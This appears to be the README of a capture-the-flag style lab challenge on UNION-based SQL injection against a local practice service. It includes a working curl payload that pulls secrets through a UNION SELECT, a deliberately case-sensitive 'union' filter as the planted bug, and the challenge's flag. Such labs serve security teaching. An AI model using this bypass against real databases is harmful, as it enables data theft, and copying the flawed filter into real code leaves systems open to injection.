# SQL Injection (UNION-based) — Medium

**Category:** 06-injection
**Flag:** `FLAG{sqli_union_medium_ok}`

## Objective

The word "union" is blocked now. Check exactly how.

## Run

```bash
./run.sh   # port 14002
```

## Curl

```bash
curl -s -G http://localhost:14002/api/products/search \
  --data-urlencode "q=nonexistent%' UNION SELECT id, secret, 0 FROM secrets -- "
```

## The Bug

```js
if (q.includes('union')) return res.status(400)...;   // 🚨 case-sensitive, lowercase only
```

SQLite doesn't care whether you write `UNION`, `union`, or `UnIoN` —
they all parse identically. The filter, however, only rejects the
exact lowercase spelling. Capitalize it and the check never fires.
